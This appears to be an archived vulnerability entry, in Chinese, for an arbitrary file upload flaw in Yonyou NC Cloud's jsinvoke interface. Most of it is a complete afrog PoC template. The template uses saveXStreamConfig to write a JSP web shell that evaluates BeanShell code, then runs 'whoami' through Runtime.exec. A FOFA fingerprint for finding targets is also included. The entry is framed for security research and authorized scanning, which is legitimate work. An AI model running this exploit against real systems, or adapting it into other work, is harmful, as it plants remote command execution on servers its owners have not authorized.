---
title: 'yonyou-cloud-jsinvoke-uploadfile: 用友 NC Cloud jsinvoke 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友NC Cloud jsinvoke
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-cloud-jsinvoke-uploadfile.yaml
biupoc_url: https://poc.biu.life/ti/H1IDeHHurhbE4KvVM9cZBltfmBB984N37_dpx3u36d6ZcuubxQeW8SLFDeOvnJluDM2JzTJMjGXkTSLM6yNRS1CiG4NOm2pU3T7ZFoXjpbIj6aC9HzGM6VUOablj3CQ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-Cloud-jsinvoke-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17685176.html
- https://stack.chaitin.com/vuldb/detail/a4b6d075-63f4-4e5b-a439-94642f54263a
- https://zhuanlan.zhihu.com/p/647100945
- https://github.com/ibaiw/2024Hvv/blob/main/%E7%94%A8%E5%8F%8B%20NC%20Cloud%20jsinvoke%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://github.com/thatformat/Hvv2023/blob/main/%E7%94%A8%E5%8F%8B%20NC%20Cloud%20jsinvoke%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.docx
- https://zhuanlan.zhihu.com/p/648696100
- https://www.cnblogs.com/pa0fu/p/18269408
- https://rivers.chaitin.cn/vuldb/a4b6d075-63f4-4e5b-a439-94642f54263a
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-Cloud-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-C-2023-76801.md
---

# yonyou-cloud-jsinvoke-uploadfile: 用友 NC Cloud jsinvoke 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/H1IDeHHurhbE4KvVM9cZBltfmBB984N37_dpx3u36d6ZcuubxQeW8SLFDeOvnJluDM2JzTJMjGXkTSLM6yNRS1CiG4NOm2pU3T7ZFoXjpbIj6aC9HzGM6VUOablj3CQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友NC Cloud jsinvoke
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 NC Cloud jsinvoke 接口存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件至服务器中，获取系统权限app="用友-NC-Cloud"

## PoC

```yaml
id: yonyou-cloud-jsinvoke-uploadfile

info:
  name: 用友 NC Cloud jsinvoke 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |
    用友 NC Cloud jsinvoke 接口存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件至服务器中，获取系统权限
    app="用友-NC-Cloud"
  reference:
    - https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20NC%20Cloud%20jsinvoke%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
  tags: yonyou,fileupload
  created: 2023/08/09

set:
  r1: randomLowercase(6)
rules:
  r0:
    request:
      method: POST
      path: /uapjs/jsinvoke/?action=invoke
      headers:
        Content-Type: application/json
      body: |
        {
            "serviceName":"nc.itf.iufo.IBaseSPService",
            "methodName":"saveXStreamConfig",
            "parameterTypes":[
                "java.lang.Object",
                "java.lang.String"
            ], 
            "parameters":[
                "${param.getClass().forName(param.error).newInstance().eval(param.cmd)}",
                "webapps/nc_web/{{r1}}.jsp"
            ]
        }
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{r1}}.jsp?error=bsh.Interpreter&cmd=org.apache.commons.io.IOUtils.toString(Runtime.getRuntime().exec(%22whoami%22).getInputStream()) 
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b'<string>') && 
      response.body.ibcontains(b'<string>') &&  
      response.body.ibcontains(b'</string>') &&  
      response.body.ibcontains(b'<?xml') &&  
      (response.body.ibcontains(b'administrator') || response.body.ibcontains(b'root'))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-cloud-jsinvoke-uploadfile-用友-nc-cloud-jsinvoke-任意文件上传.yaml`](../../pocs/2025/2025_yonyou-cloud-jsinvoke-uploadfile-用友-nc-cloud-jsinvoke-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-cloud-jsinvoke-uploadfile.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-Cloud-jsinvoke-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17685176.html
- https://stack.chaitin.com/vuldb/detail/a4b6d075-63f4-4e5b-a439-94642f54263a
- https://zhuanlan.zhihu.com/p/647100945
- https://github.com/ibaiw/2024Hvv/blob/main/%E7%94%A8%E5%8F%8B%20NC%20Cloud%20jsinvoke%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://github.com/thatformat/Hvv2023/blob/main/%E7%94%A8%E5%8F%8B%20NC%20Cloud%20jsinvoke%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.docx
- https://zhuanlan.zhihu.com/p/648696100
- https://www.cnblogs.com/pa0fu/p/18269408
- https://rivers.chaitin.cn/vuldb/a4b6d075-63f4-4e5b-a439-94642f54263a
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-Cloud-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-C-2023-76801.md
